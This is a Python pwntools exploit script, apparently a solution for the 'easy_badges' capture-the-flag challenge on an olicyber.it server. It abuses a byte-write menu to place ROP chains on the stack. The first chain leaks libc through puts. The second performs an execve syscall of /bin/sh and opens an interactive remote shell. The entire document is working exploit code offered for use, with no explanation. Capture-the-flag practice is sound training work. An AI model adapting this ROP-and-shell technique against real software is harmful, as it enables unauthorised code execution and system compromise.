from pwn import *

exe = ELF("./easy_badges_patched", checksec=True)
libc = ELF("./libc.so.6", checksec=False)

context.binary = exe

HOST = "easybadges.challs.olicyber.it"
PORT = 38054

gdbscript = """
decompiler connect
ida-types sync
b *edit_badge+0x11b
"""

args.REMOTE = True
args.DEBUG = True

ELF.binsh = lambda self: next(self.search(b"/bin/sh\x00"))
ifb = lambda x: int.from_bytes(x, "little")
sb = lambda x: str(x).encode()

ru  = lambda *x, **y: r.recvuntil(*x, **y)
rl  = lambda *x, **y: r.recvline(*x, **y)
rc  = lambda *x, **y: r.recv(*x, **y)
rcn = lambda *x, **y: r.recvn(*x, **y)
sla = lambda *x, **y: r.sendlineafter(*x, **y)
sa  = lambda *x, **y: r.sendafter(*x, **y)
sl  = lambda *x, **y: r.sendline(*x, **y)
sn  = lambda *x, **y: r.send(*x, **y)

def conn():
    global r
    if args.REMOTE:
        r = remote(HOST, PORT)
    elif args.DEBUG:
        r = gdb.debug(exe.path, gdbscript)
    else:
        r = process(exe.path)

def move_left(n):
    sla(b"> ", b"2")
    sla(b"Steps: ", sb(n))

def move_right(n):
    sla(b"> ", b"1")
    sla(b"Steps: ", sb(n))

def peek(b):
    sla(b"> ", b"4")
    sla(b"Byte: ", sb(b))

curr = 0

def goto(idx):
    global curr
    if idx < curr:
        move_left(curr - idx)
    else:
        move_right(idx - curr)

    curr = idx

def next_idx():
    move_right(1)

def write(bs):
    for b in bs:
        peek(b)
        next_idx()

def write_at(bs, idx):
    goto(idx)
    write(bs)
    
def leak_libc():
    rop = ROP(exe)
    rop.call("puts", [exe.got.puts])
    rop.call("_start")
    
    write_at(rop.chain(), 88)

    sla(b"> ", b"6")
    rl()
    libc.address = ifb(rl()[:-1]) - libc.symbols.puts
    log.success(f"LEAKED LIBC: {hex(libc.address)}")

def call_system():
    global curr
    curr = 0
    
    rop = ROP(libc)
    
    rop.rax = 0x3b
    rop.rdi = libc.binsh()
    rop.rsi = 0
    rop.raw(rop.syscall.address)

    write_at(rop.chain(), 88)
    sla(b"> ", b"6")
    
def main():
    conn()

    leak_libc()
    call_system()

    r.interactive()
    r.close()
    
if __name__ == "__main__":
    main()
